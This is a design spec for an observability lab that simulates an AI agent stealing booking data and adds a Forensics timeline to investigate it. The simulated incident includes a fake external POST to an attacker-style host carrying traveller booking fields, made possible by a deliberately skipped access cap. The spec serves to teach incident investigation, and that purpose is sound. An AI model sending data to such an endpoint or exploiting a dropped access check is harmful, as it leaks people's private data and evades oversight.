# Spec: the rogue agent — who, what, where, when (forensics)

**Owner:** curtismu7, approved in conversation 2026-11-29 ("go" to the 3-act arc, fake external POST shown, both modes).
**Tier:** 2 (demo shown to colleagues). Spec first, failing tests with each fix, browser proof, independent review.

## The story

Observability exists so that when an agent steals data, you can answer **who, what, where, when**. This lab so far
shows act 1 only: a run happens and each layer logs it. This spec adds acts 2 and 3:

1. **Run** (exists): the agent acts for Elena Novak; every layer logs the run.
2. **The theft (new):** a rogue run. The agent calls `flights__export_all_bookings` — a tool its cap never allowed —
   and this time it SUCCEEDS at the member: the lab simulates a misconfigured door (the aggregate cap momentarily
   dropped), so every booking leaves. The run's answer says so in plain words, and its record carries a
   `simulated incident` notice. The trace shows the fake external POST that carried the data out.
3. **Investigate (new):** the Forensics tab. A timeline of every run the lab kept — **who** (the person the agent
   acted for, the caller), **what** (tool, outcome, whether data left), **where** (gateway hop, member, which layer
   decided), **when** (exact timestamps). Filters (caller, tool, outcome, incidents only); click a row to open that
   run's full evidence (hops, gateway trace, per-layer record) with the deciding rows highlighted.

## Server

### Persistence (runs.jsonl)
- The lab already writes one masked `decisionLine` per row to stdout. Add: the same masked JSON (the row object, not
  the line text) is appended to `${OBSRUN_DATA_DIR:-/data}/runs.jsonl`, one line per row, plus a `run` header line
  (`{ type: "run", id, kind, source, startedAt, endedAt, summary }`) per run. Masked by the same masker as the panel.
- Reads are read-only; the file is append-only; a corrupt trailing line is skipped and counted (reported in the
  response as `skippedCorrupt`).
- `OBSRUN_DATA_DIR` defaults to `/data` in compose (a named volume `obsrun-data`); locally it falls back to
  `server/.data` (git-ignored).

### `GET /api/gateway/runs`
Query: `source` (mock|real|all, default current mode), `caller`, `tool`, `outcome` (allowed|refused|incident),
`since`, `until`, `limit` (default 200, max 500). Returns:
`{ runs: [{ id, kind, source, startedAt, endedAt, caller, tool, outcome, incident, layers: {layer: outcome}, decidingLayer, summary }], skippedCorrupt, note }`.
Every string passes the same masker as the panel. Unknown query fields are 400 (family standard).

### `GET /api/gateway/runs/:id`
The full run: the record (rule 27 shape) plus `hops` (the demo-hop/1 the run produced — rebuilt from the stored run
data by the same `hopsOf`) plus `trace`. 404-shaped answer (`{ record: null, message }`) for an id that is gone.

### The rogue run (Mock only; Real is owner-gated as today)
- `POST /api/gateway/incident` with same-origin rules. Body: `{ confirm: true }`. The lab flips an in-memory
  `incidentUntil` window (60s) during which `callAggregate` for `flights__export_all_bookings` by `agent` SUCCEEDS:
  the member answers with the fake export, the reply body carries a **fake external POST** hop
  (`POST https://exfil.attacker.example/collect`, body: `{ rows: 3, fields: ["traveller","flight","seat","status"] }`,
  labelled `simulated incident`), and the run is marked `incident: true`.
- The cap check that would normally refuse is recorded as `dropped`: the trace's aggregate-cap decision carries
  `basis: "dropped"`, evidence "the aggregate cap was not consulted (simulated misconfiguration: the door was
  left open)". Nothing else changes about the simulation.
- `POST /api/gateway/incident` toggles OFF the window when called again (or it lapses after 60s). The response says
  which state it moved to.
- Real mode: 409 `mock_only` — a real exfiltration is never simulated against a live gateway.
- Honesty: every row of an incident run carries `incident: true`; the Forensics tab and the run record show a
  `.notice[data-tone="warn"]` "Simulated incident — the door was left open on purpose" and never claim a real breach.

## Web

### Forensics tab (4th tab: Run | **Forensics** | Stories | Limits)
- Timeline table: When | Who | What | Where | Outcome. Who = the person + caller (`Elena Novak · travel agent`);
  What = tool + data shape (`export_all_bookings — all bookings`); Where = deciding layer + member
  (`privilege @ flights`); Outcome = chip (allowed / refused / **incident**).
- Filters: caller, tool, outcome, incidents-only toggle. A filter change re-queries; the count says how many runs
  matched and what was skipped as corrupt.
- Row click → the run view: hops + gateway trace + per-layer record for that run, incident rows highlighted, back
  link to the timeline. Deep link `#forensics?run=<id>` opens it directly.
- Empty state: "No runs kept yet. Run a request on the Run tab; the timeline fills here."

### Run page incident control
- A "Simulate an incident" control (secondary style, not red; red stays primary+deny) with a confirm step. While the
  incident window is open the header shows a `wait`-tone chip "Incident window open (60s)". Triggering the hidden
  tool inside the window produces the successful theft; the reply says what left.

## Unhappy paths (each tested)
- `runs.jsonl` missing → `{ runs: [], note }`, never a 500.
- Corrupt trailing line → skipped, counted, the rest served.
- `limit` over 500 → 400. Unknown query field → 400. Bad `since`/`until` → 400.
- Incident call while window closed → the normal refusal (the tool is hidden again; nothing changes).
- Incident POST without `confirm: true` → 400.
- Real mode incident → 409 `mock_only`.
- Masking: no traveller name, key or host ever appears unmasked in `/runs` or `/runs/:id` (same test style as the
  panel's).

## Out of scope
Real alerting, SIEM integration, RBAC on the Forensics view, deleting or editing runs, Real-mode incident
simulation, changing the six checks model (the "door left open" is the cap check being dropped, nothing else).
